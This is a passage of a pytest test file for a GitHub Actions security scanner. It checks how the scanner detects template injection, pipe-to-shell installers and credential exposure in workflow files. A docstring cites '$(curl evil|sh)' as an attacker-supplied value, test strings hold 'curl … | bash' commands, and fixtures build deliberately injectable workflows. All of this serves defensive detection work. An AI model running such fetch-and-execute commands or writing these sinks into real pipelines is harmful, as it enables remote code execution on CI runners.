"""Oracle test for the ci-secure scanner.

Runs ``scripts/scan.py`` against ``tests/fixtures/`` and asserts the
``{pattern: count}`` distribution matches the manifest below. Tightens
or loosens regression coverage by editing the manifest alongside the
relevant fixture / detector.

Run from the skill root:

    python -m pytest skills/ci-secure/tests/test_scan.py

or from this directory:

    pytest test_scan.py
"""

from __future__ import annotations

import json
import re
import subprocess
import sys
import time
from collections import Counter
from pathlib import Path

import pytest

_SKILL_DIR = Path(__file__).resolve().parents[1]
# Put THIS tests dir on the path only for the duration of the shim import. A
# bare insert with no matching removal leaves ci-secure's tests dir shadowing
# same-named modules for the rest of the session — the global-state class the
# shim exists to avoid.
_TESTS_DIR = str(Path(__file__).resolve().parent)
sys.path.insert(0, _TESTS_DIR)
try:
    from _scan_import import assert_is_ci_secure, load_scan  # noqa: E402
finally:
    try:
        sys.path.remove(_TESTS_DIR)
    except ValueError:                          # pragma: no cover - defensive
        pass

scan = load_scan()
_FIXTURES = _SKILL_DIR / "tests" / "fixtures"
_SCAN_SCRIPT = _SKILL_DIR / "scripts" / "scan.py"


def test_the_scan_module_under_test_is_ci_secures_own() -> None:
    """Which file won. `scan.py` is a colliding module name across the skills
    in this repo; every assertion below is worthless if a sibling's copy is the
    one that got loaded."""
    assert Path(scan.__file__).resolve().parents[1].name == "ci-secure"
    assert_is_ci_secure(scan)


def _scan_dir(root: Path) -> dict:
    """Run scan.py against an arbitrary root and return the parsed JSON.

    Subprocess (not import) to mirror real invocation. Skips if PyYAML is
    absent, matching the corpus fixtures. Used by the per-detector tests
    below, which construct minimal workflows in a tmp dir so each detector
    has self-contained positive/negative coverage independent of the shared
    fixture corpus and its aggregate manifest.
    """
    if subprocess.run(
        [sys.executable, "-c", "import yaml"], capture_output=True, text=True,
    ).returncode != 0:
        pytest.skip("PyYAML not installed in the test runner")
    result = subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(root), "--gh-impostor", "off"],
        capture_output=True, text=True, check=True,
    )
    return json.loads(result.stdout)


def _write_workflow(root: Path, name: str, content: str) -> None:
    wf_dir = root / ".github" / "workflows"
    wf_dir.mkdir(parents=True, exist_ok=True)
    (wf_dir / name).write_text(content, encoding="utf-8")


def _patterns_for_file(data: dict, basename: str) -> set[str]:
    """Patterns that fired on a specific workflow file (excludes repo-wide)."""
    return {
        f["pattern"] for f in data["findings"]
        if f.get("workflow_file", "").endswith(basename)
    }


def _all_patterns(data: dict) -> set[str]:
    return {f["pattern"] for f in data["findings"]}

# Expected pattern → finding-count manifest. Update alongside the fixture
# that exercises a new detector branch. Cross-pattern findings (e.g. a
# template-injection fixture that also fires P14.1) are counted under
# every pattern they hit.
EXPECTED_COUNTS = {
    "P14.7": 1,
    "P14.9": 1,
    "P14.10": 10,
    "P14.14": 3,
    "P14.15": 2,
    "P14.18": 1,
    "P14.19": 1,
    # 1 piped-installer occurrence + 1 mutable-fetch-then-execute occurrence:
    # the vector's two shapes, one positive fixture each. Its two negative
    # controls (a full-40-hex-pinned clone, a fetch nothing executes from)
    # must contribute nothing.
    "P14.24": 2,
    # 1 from the P14.25 positive fixture + 2 from
    # p14_8_workflow_scope_id_token.yml, whose two jobs each run `npm ci`
    # under a workflow-scope `id-token: write` — a real payoff, not an
    # artifact of the fixture being written for a removed pattern.
    "P14.25": 3,
    # P14.11 is network-gated and forced off in these offline tests — its
    # loud-skip contract is covered in test_chain_detectors.py.
}


@pytest.fixture(scope="module")
def scan_findings() -> list[dict]:
    yaml_check = subprocess.run(
        [sys.executable, "-c", "import yaml"],
        capture_output=True,
        text=True,
    )
    if yaml_check.returncode != 0:
        pytest.skip("PyYAML not installed in the test runner")

    result = subprocess.run(
        [sys.executable, str(_SCAN_SCRIPT), "--root", str(_FIXTURES),
         "--gh-impostor", "off"],
        capture_output=True,
        text=True,
        check=True,
    )
    return json.loads(result.stdout)["findings"]


def test_finding_count_matches_manifest(scan_findings: list[dict]) -> None:
    counts = Counter(f["pattern"] for f in scan_findings)
    assert dict(counts) == EXPECTED_COUNTS, (
        f"Detector output drifted from manifest.\n"
        f"  expected: {EXPECTED_COUNTS}\n"
        f"  actual:   {dict(counts)}"
    )


# Fixture files named for patterns the descope REMOVED. They are kept
# deliberately: they are the negative space of the ten-vector catalog — the
# shapes a reader might assume ci-secure still flags. `p14_1_*` (dangerous
# triggers), `p14_3_*` (broad workflow permissions), `p14_5_*` (scanner
# lock-in), `p14_12_*` (long-lived cloud creds), `p14_16_*` (checkout
# credential persistence), `p14_17_*` (`secrets: inherit`), `p14_22_*` (broad
# artifact upload), `p14_23_*` (malformed `if:`), `p5_1_*` (unpinned actions),
# `p8_3_*` (cache in a publish job) and the CODEOWNERS file all describe
# presence-shaped hygiene, not an outsider -> compromise chain. None of the
# ten may fire *because of* those shapes.
_DROPPED_PATTERN_FIXTURE_STEMS = (
    "p14_1_", "p14_3_", "p14_5_", "p14_12_", "p14_16_",
    "p14_17_", "p14_22_", "p14_23_", "p5_1_", "p8_3_",
)


def test_dropped_pattern_fixtures_produce_no_findings_of_their_own(
    scan_findings: list[dict],
) -> None:
    """The dropped-shape fixtures are negative space, and this asserts it.

    ``EXPECTED_COUNTS`` pins the exact distribution, so anything these files
    provoke lands there — but a re-admitted hygiene check that also shifted a
    count elsewhere could hide in the total. Name the allowed set instead: the
    only hits these files legitimately carry are incidental P14.10 ones (a
    fixture written for a removed pattern that also embeds a real `run:`
    template injection, e.g. `p14_1_string_trigger.yml`). Any other pattern
    firing on a dropped shape means a removed hygiene check crept back in.
    """
    by_stem: dict[str, set[str]] = {}
    for f in scan_findings:
        wf = f.get("workflow_file", "")
        for stem in _DROPPED_PATTERN_FIXTURE_STEMS:
            if stem in wf:
                by_stem.setdefault(stem, set()).add(f["pattern"])
    unexpected = {
        stem: sorted(pats - {"P14.10"})
        for stem, pats in by_stem.items()
        if pats - {"P14.10"}
    }
    assert not unexpected, (
        "a dropped-pattern fixture provoked a finding beyond the incidental "
        f"P14.10 co-occurrence — a removed hygiene check is back: {unexpected}"
    )


def test_network_gated_pattern_absent_when_the_check_did_not_run(
    scan_findings: list[dict],
) -> None:
    """P14.11 is the one network-gated chain, and this fixture scan runs
    without it enabled — so it must contribute no findings here. The caller
    learns the check was skipped from `gh_checks`, never from silence (proven
    in test_chain_detectors.py::test_scan_records_loud_skip_when_gh_unavailable).

    This replaces an older assertion that P14.11 was `detector: manual` and
    could never fire at all. That is no longer true — P14.11 has a real
    detector — so the old test asserted the opposite of the shipped contract
    and would have gone red the first time the check actually ran. It also
    asserted on P14.6, a pattern the descope removed, which could never fail.
    """
    patterns = {f["pattern"] for f in scan_findings}
    assert "P14.11" not in patterns, (
        "the impostor-SHA check did not run for this fixture, so it must not "
        "have produced findings"
    )


def test_total_finding_count(scan_findings: list[dict]) -> None:
    assert len(scan_findings) == sum(EXPECTED_COUNTS.values())


def test_p1410_does_not_fire_inside_with_blocks(scan_findings: list[dict]) -> None:
    """P14.10 must scope itself to ``run:`` scalars, not ``with:`` inputs.

    Locks in the 2026-05-13 fix that moved P14.10 from a plain regex
    (any occurrence of ``${{ github.event.* }}``) to a `yaml-run-injection`
    detector. The P14.1 negative fixture has a ``with:`` block whose
    value is ``${{ github.event.issue.number }}``; that's an action
    input, not a shell sink, and must not fire.
    """
    offenders = [
        f
        for f in scan_findings
        if f["pattern"] == "P14.10"
        and "p14_1_negative_permission_lookalike" in f["workflow_file"]
    ]
    assert offenders == [], (
        "P14.10 fired on a `with:` block input: "
        f"{[(f['workflow_file'], f['line']) for f in offenders]}"
    )


def test_p1410_line_attribution_skips_env_block(scan_findings: list[dict]) -> None:
    """The reported line must be the ``run:`` occurrence, not an earlier
    ``env:`` occurrence of the same template expression.

    Locks in the 2026-05-13 forward-cursor fix to
    `detect_yaml_run_injection`. The fixture intentionally places the
    same expression in `env:` (line 22) and `run:` (line 27); only the
    run-block sink should be reported.
    """
    hits = [
        f
        for f in scan_findings
        if f["pattern"] == "P14.10" and "p14_10_line_attribution" in f["workflow_file"]
    ]
    assert len(hits) == 1, f"Expected exactly 1 hit, got {len(hits)}"
    line = hits[0]["line"]
    assert line >= 25, (
        f"P14.10 reported line {line}; should be the run: line "
        f"(>= 25), not the env: line (22)"
    )


def test_p1410_covers_all_documented_sinks(scan_findings: list[dict]) -> None:
    """P14.10 must catch every sink the catalog prose names as in-scope — and
    only those.

    The fixture carries four template-injection lines. All four are in scope
    (`github.event.head_commit.*`, `github.event.inputs.*`,
    `github.event.client_payload.*`, and the unified `inputs.*` context).
    """
    hits_on_sinks = [
        f
        for f in scan_findings
        if f["pattern"] == "P14.10" and "p14_10_new_sinks" in f["workflow_file"]
    ]
    assert len(hits_on_sinks) == 4, (
        f"Expected 4 P14.10 hits on the new-sinks fixture, got {len(hits_on_sinks)}"
    )


def test_p1410_fires_on_modern_workflow_inputs(tmp_path: Path) -> None:
    """The unified ``inputs`` context is caller-filled for dispatch and
    reusable workflows, so its dotted form is the same source as its bracket
    form and the legacy ``github.event.inputs`` spelling."""
    _write_workflow(tmp_path, "reusable.yml", (
        "on:\n"
        "  workflow_call:\n"
        "    inputs:\n"
        "      env_name:\n"
        "        type: string\n"
        "jobs:\n"
        "  deploy:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "deploying to ${{ inputs.env_name }}"\n'
    ))
    assert "P14.10" in _patterns_for_file(_scan_dir(tmp_path), "reusable.yml")

    dispatch_root = tmp_path / "dispatch"
    _write_workflow(dispatch_root, "reusable.yml", (
        "on:\n"
        "  workflow_dispatch:\n"
        "    inputs:\n"
        "      env_name:\n"
        "        required: true\n"
        "jobs:\n"
        "  deploy:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "deploying to ${{ github.event.inputs.env_name }}"\n'
    ))
    assert "P14.10" in _patterns_for_file(
        _scan_dir(dispatch_root), "reusable.yml"
    ), "the legacy workflow_dispatch spelling must still fire"


def test_p1410_ignores_github_generated_value_shape_safe_fields(tmp_path: Path) -> None:
    """django / infisical shape: a `run:` step interpolating `${{
    github.event.pull_request.number }}` and the sha/boolean family.

    These are GitHub-generated values — an integer, a 40-hex object id, a
    boolean — with no room for a shell metacharacter. Flagging them made a
    whole repo's report (infisical: 2 of 2 findings) false HIGHs and buried
    the text-shaped sinks that are real.
    """
    _write_workflow(tmp_path, "safe_fields.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  check:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: |\n"
        "          git fetch origin "
        "pull/${{ github.event.pull_request.number }}/head:pr\n"
        "          git checkout ${{ github.event.pull_request.head.sha }}\n"
        "          echo base ${{ github.event.pull_request.base.sha }}\n"
        "          echo fork ${{ github.event.pull_request.head.repo.fork }}\n"
        "          echo merged ${{ github.event.pull_request.merged }}\n"
        "          echo run ${{ github.event.workflow_run.id }}\n"
        "          echo who ${{ github.event.issue.user.login }}\n"
        "          echo by ${{ github.event.sender.login }}\n"
    ))
    assert "P14.10" not in _patterns_for_file(_scan_dir(tmp_path), "safe_fields.yml")

    text_root = tmp_path / "text"
    _write_workflow(text_root, "safe_fields.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  check:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: |\n"
        "          echo number ${{ github.event.pull_request.number }}\n"
        "          echo title ${{ github.event.pull_request.title }}\n"
    ))
    data = _scan_dir(text_root)
    hits = [
        f for f in data["findings"]
        if f["pattern"] == "P14.10" and f["workflow_file"].endswith("safe_fields.yml")
    ]
    assert len(hits) == 1, (
        "a PR title on the same step is still a shell-injection sink and must "
        f"fire exactly once; got {[(h['line'], h['evidence']) for h in hits]}"
    )
    assert "title" in hits[0]["evidence"]


def test_p1410_shape_safe_names_do_not_excuse_caller_filled_fields(
    tmp_path: Path,
) -> None:
    """`client_payload.sha` and `github.event.inputs.sha` must still fire.

    The value-shape exclusion holds only where GitHub fills the field in.
    `repository_dispatch` bodies and `workflow_dispatch` inputs are filled in by
    whoever fired the event, so a key spelled `sha`, `id` or `number` there is
    just a name an attacker chose to be reassuring — the value can be
    `$(curl evil|sh)`. Suppressing these silenced a live RCE sink.
    """
    _write_workflow(tmp_path, "dispatch.yml", (
        "on:\n"
        "  repository_dispatch:\n"
        "    types: [build]\n"
        "  workflow_dispatch:\n"
        "    inputs:\n"
        "      sha:\n"
        "        required: true\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: git checkout ${{ github.event.client_payload.sha }}\n"
        "      - run: echo id ${{ github.event.client_payload.id }}\n"
        "      - run: echo num ${{ github.event.client_payload.number }}\n"
        "      - run: echo built ${{ github.event.inputs.sha }}\n"
        # A `.login` under a caller-filled prefix is NOT the GitHub-enforced
        # login charset — the caller invented the key — so it stays a sink.
        "      - run: echo who ${{ github.event.client_payload.user.login }}\n"
    ))
    hits = [
        f for f in _scan_dir(tmp_path)["findings"]
        if f["pattern"] == "P14.10" and f["workflow_file"].endswith("dispatch.yml")
    ]
    assert len(hits) == 5, (
        "every caller-filled field is a sink whatever it is named; got "
        f"{[(h['line'], h['evidence']) for h in hits]}"
    )


def test_p1410_modern_bare_inputs_context_is_caller_filled(
    tmp_path: Path,
) -> None:
    """`inputs.sha` — the modern `workflow_dispatch` / `workflow_call`
    spelling — is filled in by the caller exactly like the legacy
    `github.event.inputs.sha`. The allowlist only knew the legacy spelling,
    so a repo written the modern way had its input sinks suppressed by name.
    """
    assert not scan._is_shape_safe_expression("${{ inputs.sha }}")
    assert not scan._is_shape_safe_expression("${{ inputs.pr.head_sha }}")
    # Named in the caller-filled list in its own right. Today the
    # `github.*` anchor also rules it out, so this is belt AND braces — but the
    # list is what the catalog is checked against, and what a future change to
    # the anchor rule would be measured by.
    assert "inputs." in scan._ATTACKER_FILLED_PREFIXES


@pytest.mark.parametrize("expression", [
    "inputs['max-items']",
    'inputs [ "max-items" ]',
    "github.event.inputs['max-items']",
    'github.event.inputs [ "max-items" ]',
    "github.event['inputs']['max-items']",
    'github.event["client_payload"]["command"]',
    "github.event['pull_request']['title']",
    "github.event['pull_request'].title",
    "github.event['pull_request'].head['ref']",
    "github.event['client_payload'].data['command']",
    "inputs.max_items",
    "github.event.inputs.max_items",
])
def test_bracket_indexed_attacker_inputs_reach_both_shell_sinks(
    tmp_path: Path, expression: str,
) -> None:
    direct = tmp_path / "direct"
    _write_workflow(direct, "sink.yml", (
        "on: workflow_dispatch\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f'      - run: echo "${{{{ {expression} }}}}"\n'
    ))
    direct_hits = [
        finding for finding in _scan_dir(direct)["findings"]
        if finding["pattern"] == "P14.10"
    ]
    assert len(direct_hits) == 1, direct_hits
    assert direct_hits[0]["line"] == 6
    assert expression in direct_hits[0]["evidence"]

    deferred = tmp_path / "deferred"
    _write_workflow(deferred, "sink.yml", (
        "on: workflow_dispatch\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f'      - run: echo "VALUE=${{{{ {expression} }}}}" >> "$GITHUB_ENV"\n'
    ))
    deferred_hits = [
        finding for finding in _scan_dir(deferred)["findings"]
        if finding["pattern"] == "P14.15"
    ]
    assert len(deferred_hits) == 1, deferred_hits
    assert deferred_hits[0]["line"] == 6
    assert expression in deferred_hits[0]["evidence"]


@pytest.mark.parametrize("expression", [
    "secrets['TOKEN']",
    "env['TARGET']",
    "matrix['os']",
    "needs['build'].outputs.value",
    'steps["prepare"].outputs.value',
])
def test_bracket_indexing_does_not_promote_non_source_contexts(
    tmp_path: Path, expression: str,
) -> None:
    _write_workflow(tmp_path, "safe.yml", (
        "on: push\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f'      - run: echo "${{{{ {expression} }}}}"\n'
        f'      - run: echo "VALUE=${{{{ {expression} }}}}" >> "$GITHUB_ENV"\n'
    ))
    patterns = _patterns_for_file(_scan_dir(tmp_path), "safe.yml")
    assert "P14.10" not in patterns
    assert "P14.15" not in patterns


def test_dynamic_bracket_index_is_silent_and_does_not_crash(tmp_path: Path) -> None:
    expression = "inputs[matrix.k]"
    _write_workflow(tmp_path, "safe.yml", (
        "on: workflow_dispatch\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f'      - run: echo "${{{{ {expression} }}}}"\n'
        f'      - run: echo "VALUE=${{{{ {expression} }}}}" >> "$GITHUB_ENV"\n'
    ))
    patterns = _patterns_for_file(_scan_dir(tmp_path), "safe.yml")
    assert "P14.10" not in patterns
    assert "P14.15" not in patterns


def test_bracket_normalizer_is_linear_on_a_50000_character_key() -> None:
    def elapsed(key_length: int) -> float:
        text = '${{ inputs["' + "x" * key_length + '"] }}'
        started = time.perf_counter()
        normalized = scan._normalize_context_brackets(text)
        duration = time.perf_counter() - started
        assert len(normalized) == len(text)
        assert "inputs." + "x" * key_length in normalized
        return duration

    half = elapsed(25_000)
    full = elapsed(50_000)
    assert full < 1.0
    assert full <= half * 4 + 0.05


def test_bracket_indexed_github_generated_shape_stays_safe(tmp_path: Path) -> None:
    _write_workflow(tmp_path, "safe.yml", (
        "on: pull_request\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: echo \"${{ github.event.pull_request['number'] }}\"\n"
    ))
    assert "P14.10" not in _patterns_for_file(_scan_dir(tmp_path), "safe.yml")


def test_bracket_normalization_does_not_consume_an_embedded_expression(
    tmp_path: Path,
) -> None:
    expression = "${{ github.event.pull_request.title }}"
    _write_workflow(tmp_path, "sink.yml", (
        "on: pull_request\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        f'      - run: echo "inputs[\'{expression}\']"\n'
        f'      - run: echo "VALUE=inputs[\'{expression}\']" >> "$GITHUB_ENV"\n'
    ))
    patterns = _patterns_for_file(_scan_dir(tmp_path), "sink.yml")
    assert "P14.10" in patterns
    assert "P14.15" in patterns


def test_multiline_bracket_lookup_does_not_shift_a_later_finding(
    tmp_path: Path,
) -> None:
    _write_workflow(tmp_path, "sink.yml", (
        "on: workflow_dispatch\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: |\n"
        "          echo \"${{ inputs[\n"
        "            'first'\n"
        "          ] }}\"\n"
        "      - run: echo \"VALUE=${{ inputs.name }}\" >> \"$GITHUB_ENV\"\n"
    ))
    hits = [
        finding for finding in _scan_dir(tmp_path)["findings"]
        if finding["pattern"] == "P14.15"
    ]
    assert len(hits) == 1, hits
    assert hits[0]["line"] == 10
    assert "inputs.name" in hits[0]["evidence"]


def test_shape_safe_allowlist_only_ever_touches_template_expressions() -> None:
    """The exclusion is an argument about `${{ … }}` VALUE SHAPES.

    The same run-scalar detector also carries the shell-command patterns
    (`curl … | bash`). Running a `${{ }}`-shaped allowlist over arbitrary shell
    text means one unlucky future suffix silently suppresses a HIGH finding —
    so anything that is not a template expression is never shape-safe.
    """
    assert not scan._is_shape_safe_expression(
        'curl -fsSL "<installer-url>" | bash')
    # The mutation canary: shell text that CONTAINS a live `_SAFE_EXPR_SUFFIXES`
    # member (`.merged`). If the `${{`-prefix gate were ever relaxed to a
    # containment check, this line — not the one above — is what fails.
    assert not scan._is_shape_safe_expression(
        'curl -fsSL "<installer-url>/toolchain.merged" | bash')
    assert not scan._is_shape_safe_expression("git rev-parse HEAD > out.sha")
    # The load-bearing case for the gate specifically: text that WOULD pass
    # every downstream rule — a fully-qualified `github.*` path with a
    # shape-safe suffix — but is not a template expression at all, so no
    # substitution is happening and the value-shape argument does not apply.
    assert not scan._is_shape_safe_expression(
        "github.event.pull_request.number")
    assert not scan._is_shape_safe_expression(
        "echo github.event.pull_request.head.sha")
    # And the real thing still is.
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.number }}")


def test_shape_safe_suffixes_are_anchored_to_github_context_paths() -> None:
    """A bare `endswith` suppressed ANY text ending in `.sha`. The exclusion
    is only sound for a fully-qualified `github.*` context path."""
    assert not scan._is_shape_safe_expression("${{ steps.x.outputs.sha }}")
    assert not scan._is_shape_safe_expression("${{ env.BRANCH_ID }}")
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.head.sha }}")


def test_text_shaped_suffixes_still_fire_by_name() -> None:
    """`.ref` and `.title` are text. Only an aggregate corpus count would have
    noticed either one drifting into the allowlist."""
    assert not scan._is_shape_safe_expression("${{ github.head_ref }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.pull_request.head.ref }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.issue.title }}")


def test_every_fallback_operand_is_judged_not_only_the_first() -> None:
    """Review finding: judging only the FIRST operand of `${{ A || B }}`
    assumes A is always truthy. It is not — an event field absent on THIS
    event is empty, and then B is what reaches the shell. Every operand has to
    be shape-safe for the expression to be.
    """
    # The gap: a shape-safe but FALSY-able primary with attacker text behind
    # it. On an `issues` trigger there is no pull_request object at all.
    assert not scan._is_shape_safe_expression(
        "${{ github.event.pull_request.number || github.event.issue.title }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.pull_request.merged || github.event.issue.body }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.pull_request.head.sha || "
        "github.event.head_commit.message }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.workflow_run.id || github.event.client_payload.cmd }}")
    # The cal.com case this `||` support was added for — a text-shaped primary
    # is not laundered by a safe fallback.
    assert not scan._is_shape_safe_expression(
        "${{ github.head_ref || github.ref_name }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.pull_request.title || '' }}")
    assert not scan._is_shape_safe_expression(
        "${{ github.event.issue.title || github.sha }}")
    # Counter-guard: every operand shape-safe (or an author-written literal)
    # stays excluded, or the fix would flag every fallback in existence.
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.number || 0 }}")
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.number || github.event.issue.number }}")
    assert scan._is_shape_safe_expression(
        "${{ github.event.pull_request.merged || 'false' }}")


def test_the_allowlist_matches_the_catalog_prose_that_documents_it() -> None:
    """The code's exclusion lists and the catalog's sentence describing them
    can drift silently — and did: the catalog named a `github.event.action`
    exclusion the P14.10 regex can never match, describing a false-positive
    class that never existed. Every field the catalog claims is excluded must
    actually be excluded, and every namespace it claims is never excluded must
    actually still fire.
    """
    catalog = (_SKILL_DIR / "references" / "security-patterns.md").read_text(
        encoding="utf-8")
    sentence = next(
        ln for ln in catalog.splitlines()
        if ln.startswith("**Anti-pattern**") and "value shape" in ln
    )
    excluded = sentence.split("The exclusion only ever applies")[0]
    _, sep, caller_filled = sentence.partition("The exclusion also turns on")
    assert sep, "the catalog sentence no longer names its caller-filled clause"
    # Every `.suffix` the prose claims is excluded really is.
    claimed = re.findall(r"`(\.[A-Za-z_.]+)`", excluded)
    assert claimed, "the catalog sentence lists no excluded suffixes"
    for suffix in claimed:
        expr = "${{ github.event.pull_request" + suffix + " }}"
        assert scan._is_shape_safe_expression(expr), (
            f"the catalog says {suffix} is excluded, but the code still "
            f"flags {expr}"
        )
    # Every code suffix is documented.
    for suffix in scan._SAFE_EXPR_SUFFIXES:
        assert f"`{suffix}`" in excluded or any(
            c.endswith(suffix) for c in claimed
        ), f"the code excludes {suffix} and the catalog never says so"
    # Every namespace the prose calls caller-filled is still in scope.
    namespaces = re.findall(r"`([A-Za-z_.]+)\.\*`", caller_filled)
    assert namespaces, "the catalog names no caller-filled namespaces"
    for ns in namespaces:
        assert f"{ns}." in scan._ATTACKER_FILLED_PREFIXES, (
            f"the catalog says {ns}.* is never excluded, but the code's "
            f"attacker-filled prefixes are {scan._ATTACKER_FILLED_PREFIXES}"
        )
    for prefix in scan._ATTACKER_FILLED_PREFIXES:
        assert f"`{prefix}*`" in caller_filled, (
            f"the code never excludes {prefix}* and the catalog never says so"
        )
    # The P14.10 regex only matches `github.event.<issue|comment|pull_request|
    # discussion|workflow_run|head_commit|inputs|client_payload>.*`,
    # `github.event.inputs.*` and `github.head_ref`. A bare
    # `github.event.action` is not a match, so an "exclusion" for it describes
    # a false-positive class that never existed.
    assert "github.event.action" not in sentence, (
        "github.event.action is not a P14.10 match and must not be described "
        "as an exclusion"
    )


def test_two_distinct_sinks_on_one_line_are_both_named(
    tmp_path: Path,
) -> None:
    """One line, two DIFFERENT injectable expressions.

    Occurrences dedupe by (pattern, file, line) — right, because it is one line
    to fix. But the kept finding named only the first expression and the second
    vanished, so a reader who fixed what the finding named left a live sink on
    the same line.
    """
    _write_workflow(tmp_path, "two_sinks.yml", (
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  check:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "${{ github.event.issue.title }} '
        '${{ github.head_ref }}"\n'
    ))
    hits = [
        f for f in _scan_dir(tmp_path)["findings"]
        if f["pattern"] == "P14.10" and f["workflow_file"].endswith("two_sinks.yml")
    ]
    assert len(hits) == 1, f"one line is one occurrence; got {len(hits)}"
    evidence = hits[0]["evidence"]
    assert "github.event.issue.title" in evidence
    assert "github.head_ref" in evidence, (
        "the second sink on the line was dropped without a trace: "
        f"{evidence!r}"
    )
    assert "<-- here:" in evidence, (
        "the kept finding must NAME both matched expressions, not just quote "
        f"a line that happens to contain them: {evidence!r}"
    )


# -----------------------------------------------------------------------------
# Negative-fixture assertions
#
# Each test below pins one fixture to "must produce zero findings for its
# target pattern". The aggregate manifest above would still catch a
# scanner regression that moved the count globally, but a future change
# that re-broke ONE detector branch could be hidden by an offsetting
# change elsewhere. Per-fixture assertions remove that risk.
# -----------------------------------------------------------------------------


def _findings_for(
    scan_findings: list[dict], pattern: str, fixture_stem: str
) -> list[dict]:
    return [
        f
        for f in scan_findings
        if f["pattern"] == pattern and fixture_stem in f["workflow_file"]
    ]


def test_no_p1410_on_safe_extraction(scan_findings: list[dict]) -> None:
    """P14.10 must not fire when `github.event.*` lives only in env: / with:."""
    offenders = _findings_for(
        scan_findings, "P14.10", "p14_10_negative_safe_extraction"
    )
    assert offenders == [], (
        "P14.10 fired on the safe-extraction fixture: "
        f"{[(f['workflow_file'], f['line']) for f in offenders]}"
    )


def test_no_p1414_on_narrow_tojson(scan_findings: list[dict]) -> None:
    """P14.14 must require the closing paren to follow `secrets|github|env` directly."""
    offenders = _findings_for(
        scan_findings, "P14.14", "p14_14_negative_narrow_tojson"
    )
    assert offenders == [], (
        "P14.14 fired on a narrow toJSON expression: "
        f"{[(f['workflow_file'], f['line']) for f in offenders]}"
    )


def test_no_p1415_on_safe_env_write(scan_findings: list[dict]) -> None:
    """P14.15 must not fire when no untrusted-source expression is on the redirect line."""
    offenders = _findings_for(
        scan_findings, "P14.15", "p14_15_negative_safe_env_write"
    )
    assert offenders == [], (
        "P14.15 fired on a safe env/path write: "
        f"{[(f['workflow_file'], f['line']) for f in offenders]}"
    )


def test_no_p1424_on_download_then_verify(scan_findings: list[dict]) -> None:
    """P14.24 must not fire when a script is downloaded, checksum-verified,
    then run locally (no fetch-and-pipe-to-shell)."""
    offenders = _findings_for(
        scan_findings, "P14.24", "p14_24_negative_download_then_verify"
    )
    assert offenders == [], (
        "P14.24 fired on download-then-verify: "
        f"{[(f['workflow_file'], f['line']) for f in offenders]}"
    )


def test_no_p1419_on_safe_cache_path(scan_findings: list[dict]) -> None:
    """P14.19 must distinguish a credential file (~/.npmrc) from a benign
    cache dir (~/.npm) — the safe-path fixture must stay silent."""
    offenders = _findings_for(
        scan_findings, "P14.19", "p14_19_negative_safe_cache_path"
    )
    assert offenders == [], (
        "P14.19 fired on a safe cache path: "
        f"{[(f['workflow_file'], f['line']) for f in offenders]}"
    )


def test_p1419_fires_on_credential_cache_path(scan_findings: list[dict]) -> None:
    """P14.19 (yaml-job-correlated: credential-file-in-cache-or-artifact)
    must fire when a cache/upload path is a known credential file."""
    hits = _findings_for(scan_findings, "P14.19", "p14_19_credential_in_cache_path")
    assert len(hits) == 1, f"Expected exactly 1 P14.19 hit, got {len(hits)}: {hits}"


def test_p147_fires_on_pr_target_with_cache(scan_findings: list[dict]) -> None:
    """P14.7 (yaml-workflow-correlated: untrusted-trigger-writes-cache)
    must fire when `pull_request_target` coexists with a cache-writing
    step in any job."""
    hits = _findings_for(scan_findings, "P14.7", "p14_7_pr_target_writes_cache")
    assert len(hits) == 1, (
        f"Expected exactly 1 P14.7 hit, got {len(hits)}: {hits}"
    )


def test_unparseable_workflow_is_a_coverage_gap_not_silently_clean(
    tmp_path: Path,
) -> None:
    """A workflow that fails to YAML-parse must surface as an explicit
    coverage gap, never be silently reported as clean.

    Regression for the false-negative where a file the static detectors
    couldn't parse fired ZERO findings yet was counted as scanned: a repo
    owner reading the report would believe a file with HIGH issues passed
    every check when it was never evaluated. The broken fixture below
    carries both an `on: pull_request_target` trigger (P14.1) and a
    `${{ github.event.* }}` run injection (P14.10) precisely to prove the
    gap is surfaced even when real issues are present in the raw text.
    """
    yaml_check = subprocess.run(
        [sys.executable, "-c", "import yaml"], capture_output=True, text=True,
    )
    if yaml_check.returncode != 0:
        pytest.skip("PyYAML not installed in the test runner")

    wf_dir = tmp_path / ".github" / "workflows"
    wf_dir.mkdir(parents=True)
    # Unterminated flow sequence on the last line → guaranteed ParserError.
    (wf_dir / "broken.yml").write_text(
        "name: broken\n"
        "on:\n"
        "  pull_request_target:\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
